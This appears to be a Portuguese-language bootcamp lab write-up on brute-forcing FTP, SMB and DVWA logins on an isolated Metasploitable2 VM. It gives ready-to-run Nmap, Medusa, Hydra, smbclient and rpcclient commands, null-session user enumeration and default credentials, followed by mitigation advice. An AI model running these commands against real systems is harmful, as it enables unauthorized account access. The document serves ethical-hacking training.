# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Desafio de projeto do Bootcamp **DIO - AWS Cibersegurança**, módulo "Pentest e Hacking Ético:
OSINT, Nmap, Engenharia Social e Força Bruta".

Laboratório prático de força bruta de credenciais contra um ambiente intencionalmente
vulnerável, usando Kali Linux como atacante e Metasploitable2 como alvo.

## Ambiente

| Componente | Detalhe |
|---|---|
| Hipervisor | Hyper-V (Windows) |
| Rede | Switch interno `KaliSwitch` (host-only), sub-rede `192.168.60.0/24` |
| Atacante | Kali Linux 2026.4, IP `192.168.60.10` |
| Alvo | Metasploitable2 (Ubuntu 8.04, kernel 2.6.24), IP `192.168.60.20` |
| Host | `192.168.60.1` (gateway da rede interna) |

O alvo nunca teve acesso à internet nem a qualquer rede além desse switch interno —
isolamento total do ambiente de testes.

## Reconhecimento (Nmap)

```
nmap -sV -sC -p- -oN nmap_full.txt 192.168.60.20
```

Resultado completo em [`evidence/01-nmap-full-scan.txt`](evidence/01-nmap-full-scan.txt).
Principais serviços encontrados:

| Porta | Serviço | Versão | Observação |
|---|---|---|---|
| 21/tcp | FTP | vsftpd 2.3.4 | Login anônimo permitido |
| 22/tcp | SSH | OpenSSH 4.7p1 | — |
| 80/tcp | HTTP | Apache 2.2.8 | Hospeda o DVWA |
| 139,445/tcp | SMB | Samba 3.0.20-Debian | `message_signing: disabled` |
| 3306/tcp | MySQL | 5.0.51a | — |
| 5432/tcp | PostgreSQL | 8.3.0 | — |

## Cenário 1 — Força bruta em FTP

Wordlists simples usadas em todo o laboratório:

- `users.txt`: `msfadmin, admin, root, user, service, user1`
- `passwords.txt`: `123456, password, msfadmin, toor, admin, test, qwerty, letmein, batman, service`

```
medusa -h 192.168.60.20 -U users.txt -P passwords.txt -M ftp -t 4 -f
```

**Resultado:** `msfadmin:msfadmin` — credencial válida encontrada na primeira tentativa com
esse usuário. Evidência: [`evidence/02-medusa-ftp.txt`](evidence/02-medusa-ftp.txt).

## Cenário 2 — Enumeração e força bruta em SMB

Enumeração de usuários via sessão nula (sem autenticação) — falha clássica de configuração
do Samba:

```
smbclient -L //192.168.60.20/ -N
rpcclient -U "" -N 192.168.60.20 -c "enumdomusers"
```

Resultado: lista completa de usuários reais do sistema operacional exposta via SMB
(`msfadmin`, `root`, `postgres`, `mysql`, `proftpd`, `sshd`, etc. — 34 contas no total).

Força bruta com a lista obtida:

```
medusa -h 192.168.60.20 -U users.txt -P passwords.txt -M smbnt -t 4 -f
```

**Resultado:** `msfadmin:msfadmin` — acesso confirmado ao share `ADMIN$`.
Evidência completa: [`evidence/04-smb-enum-and-medusa.txt`](evidence/04-smb-enum-and-medusa.txt).

(Execução adicional de `enum4linux -a` interrompida por tempo de laboratório; saída parcial
em [`evidence/03-enum4linux.txt`](evidence/03-enum4linux.txt) já confirma sessão nula ativa e
workgroup `WORKGROUP`.)

## Cenário 3 — Automação de tentativas em formulário web (DVWA)

O Metasploitable2 já inclui o DVWA (Damn Vulnerable Web Application) em
`http://192.168.60.20/dvwa/`. Usado o Hydra, mais adequado que o Medusa para formulários
HTTP (`http-post-form`):

```
hydra -L users.txt -P passwords.txt 192.168.60.20 \
  http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -t 4
```

**Resultado:** `admin:password` — credencial padrão documentada do próprio DVWA confirmada
por automação. Evidência: [`evidence/05-hydra-dvwa.txt`](evidence/05-hydra-dvwa.txt).

## Validação de acesso

- FTP: login manual com `msfadmin:msfadmin` confirma acesso de shell via `vsftpd`.
- SMB: `smbclient //192.168.60.20/ADMIN$ -U msfadmin%msfadmin` confirma acesso ao share
  administrativo.
- DVWA: sessão autenticada obtida com `admin:password`, painel administrativo acessível.

## Recomendações de mitigação

1. **Eliminar credenciais padrão/fracas** — trocar toda senha padrão (`msfadmin`, `password`,
   `admin`) antes de qualquer serviço entrar em produção.
2. **Desabilitar login anônimo em FTP e sessão nula em SMB** — ambos permitiram enumeração
   sem nenhuma credencial, dando ao atacante uma lista de usuários válida antes mesmo da
   força bruta começar.
3. **Bloqueio de conta e rate limiting** — `fail2ban` (SSH/FTP) e `mod_security`/rate
   limiting (aplicações web) para travar IPs após N tentativas falhas.
4. **MFA onde possível** — reduz o impacto de uma senha comprometida mesmo que a força
   bruta tenha sucesso.
5. **Segmentação de rede** — nunca expor serviços administrativos (SMB, RPC, MySQL,
   PostgreSQL) diretamente à internet; manter atrás de VPN/bastion.
6. **Atualização de versões** — todos os serviços do alvo datam de 2008-2010 (vsftpd 2.3.4,
   Samba 3.0.20, Apache 2.2.8), com CVEs públicas conhecidas independentemente da força
   bruta.

## Disclaimer

Laboratório executado inteiramente em rede interna isolada (`host-only`), sem acesso à
internet, contra uma VM intencionalmente vulnerável (Metasploitable2) distribuída pela
Rapid7 exatamente para esse fim educacional. Nenhum sistema de terceiros foi alvo deste
teste.
